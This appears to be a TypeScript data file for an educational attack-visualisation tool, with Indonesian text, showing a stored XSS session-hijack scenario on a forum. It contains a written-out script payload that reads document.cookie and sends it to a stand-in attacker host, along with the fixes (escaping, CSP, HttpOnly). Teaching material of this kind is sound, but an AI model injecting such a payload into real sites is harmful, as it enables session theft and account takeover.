import type { ScenarioBranch } from "@/types/scenario";

const XSS_HEAD =
  "POST /api/comments HTTP/1.1\nHost: forum.example.com\nContent-Type: application/json";
const XSS_BODY = '{"comment":"Bagus! <script>fetch(\'https://198.51.100.99/?c=\'+document.cookie)</script>"}';
const XSS_TOKEN = "<script>fetch('https://198.51.100.99/?c='+document.cookie)</script>";
const XSS_IDX = XSS_BODY.indexOf(XSS_TOKEN);

export const xssSessionHijackAttackBranch: ScenarioBranch = {
  nodes: ["attacker", "internet", "web-server", "database", "victim-browser", "c2-server"],
  nodeLabels: {
    attacker: { name: "Penyerang", address: "198.51.100.44" },
    internet: { name: "Internet", address: "Jalur Publik" },
    "web-server": { name: "Forum Web", address: "203.0.113.10" },
    database: { name: "DB Komentar", address: "10.0.20.30" },
    "victim-browser": { name: "Browser Korban", address: "192.0.2.15" },
    "c2-server": { name: "Server Kolektor", address: "198.51.100.99" },
  },
  latency: {
    "attacker-internet": 0.015,
    "internet-web-server": 0.018,
    "web-server-database": 0.003,
    "victim-browser-internet": 0.015,
    "internet-c2-server": 0.016,
  },
  steps: [
    {
      index: 0,
      title: "Simpan Payload XSS ke Server",
      summary: "Penyerang mengirim komentar berisi tag <script>",
      detail:
        "Penyerang mengirim payload JavaScript di kolom komentar tanpa sanitasi, lalu Forum Web menyimpannya apa adanya ke basis data.",
      killChainPhase: 3,
      focusNodes: ["attacker", "internet", "web-server", "database"],
      nodeStates: {
        attacker: { badge: "INJEKSI", tone: "attacker" },
        database: { badge: "TERSIMPAN", tone: "target" },
      },
      facts: [
        { label: "Endpoint", value: "POST /api/comments" },
        { label: "Payload", value: "<script>fetch(...)</script>" },
      ],
    },
    {
      index: 1,
      title: "Korban Memuat Halaman Terinfeksi",
      summary: "Browser korban mengeksekusi skrip secara otomatis",
      detail:
        "Saat korban membuka thread forum, server merender komentar mentah ke HTML. Browser korban tidak dapat membedakan kode aplikasi asli dengan skrip penyerang.",
      killChainPhase: 4,
      focusNodes: ["victim-browser", "internet", "web-server"],
      nodeStates: {
        "victim-browser": { badge: "EKSEKUSI JS", tone: "compromised" },
      },
      facts: [
        { label: "Konteks", value: "Origin forum.example.com" },
        { label: "Akses DOM", value: "document.cookie terbaca" },
      ],
    },
    {
      index: 2,
      title: "Cookie Sesi Dieksfiltrasi",
      summary: "Token sesi korban dikirim ke Server Kolektor",
      detail:
        "Karena cookie tidak memiliki atribut HttpOnly, skrip membaca document.cookie dan mengirimkannya ke server milik penyerang.",
      killChainPhase: 7,
      focusNodes: ["victim-browser", "internet", "c2-server"],
      nodeStates: {
        "c2-server": { badge: "SESI DICURI", tone: "attacker" },
      },
      facts: [
        { label: "Dampak", value: "Account Takeover (ATO)" },
        { label: "Data Bocor", value: "session=eyJ..." },
      ],
    },
  ],
  events: [
    {
      id: "xss-atk-1",
      stepIndex: 0,
      type: "packet",
      from: "attacker",
      via: ["internet"],
      to: "web-server",
      tone: "amber",
      packetLabel: "POST /api/comments (<script>...)",
      row: {
        no: 1,
        timeSec: 0.0,
        source: "198.51.100.44",
        destination: "203.0.113.10",
        protocol: "HTTPS",
        info: "POST /api/comments payload Stored XSS",
        sizeLabel: "294 B",
        status: "suspicious",
      },
      inspector: {
        kind: "http",
        seenOn: "Tepi Publik → Forum Web",
        direction: "request",
        rawHead: XSS_HEAD,
        rawBody: XSS_BODY,
        highlights: [
          {
            start: XSS_HEAD.length + 2 + XSS_IDX,
            end: XSS_HEAD.length + 2 + XSS_IDX + XSS_TOKEN.length,
            label: "Payload Stored XSS",
            tone: "danger",
            explanation:
              "Tag <script> akan dieksekusi di browser setiap pengunjung halaman jika dirender langsung ke HTML.",
          },
        ],
      },
    },
    {
      id: "xss-atk-2",
      stepIndex: 0,
      type: "packet",
      from: "web-server",
      to: "database",
      tone: "amber",
      packetLabel: "INSERT INTO comments (mentah)",
      quick: true,
      row: {
        no: 2,
        timeSec: 0.036,
        source: "203.0.113.10",
        destination: "10.0.20.30",
        protocol: "PGSQL",
        info: "Menyimpan string <script> tanpa sanitasi",
        sizeLabel: "180 B",
        status: "suspicious",
      },
    },
    {
      id: "xss-atk-3",
      stepIndex: 1,
      type: "packet",
      from: "web-server",
      via: ["internet"],
      to: "victim-browser",
      tone: "red",
      packetLabel: "200 OK (HTML mengandung <script>)",
      row: {
        no: 3,
        timeSec: 1.12,
        source: "203.0.113.10",
        destination: "192.0.2.15",
        protocol: "HTTPS",
        info: "HTML halaman forum menyisipkan komentar berbahaya",
        sizeLabel: "4.2 KB",
        status: "exploit",
      },
    },
    {
      id: "xss-atk-4",
      stepIndex: 2,
      type: "packet",
      from: "victim-browser",
      via: ["internet"],
      to: "c2-server",
      tone: "red",
      packetLabel: "GET /?c=session=eyJ... (Exfil)",
      row: {
        no: 4,
        timeSec: 1.18,
        source: "192.0.2.15",
        destination: "198.51.100.99",
        protocol: "HTTPS",
        info: "Skrip mengirim document.cookie korban ke kolektor penyerang",
        sizeLabel: "212 B",
        status: "exploit",
      },
    },
  ],
  outro: {
    title: "Sesi Korban Berhasil Dibajak",
    subtitle: "Skrip berjalan di origin tepercaya aplikasi",
    summary:
      "Tanpa output encoding, HttpOnly cookie, dan CSP, satu komentar berbahaya cukup untuk mengambil alih akun seluruh pengunjung halaman.",
    facts: [
      { label: "Akar Masalah", value: "innerHTML / HTML mentah" },
      { label: "Perbaikan", value: "Escaping + CSP + HttpOnly" },
    ],
  },
};
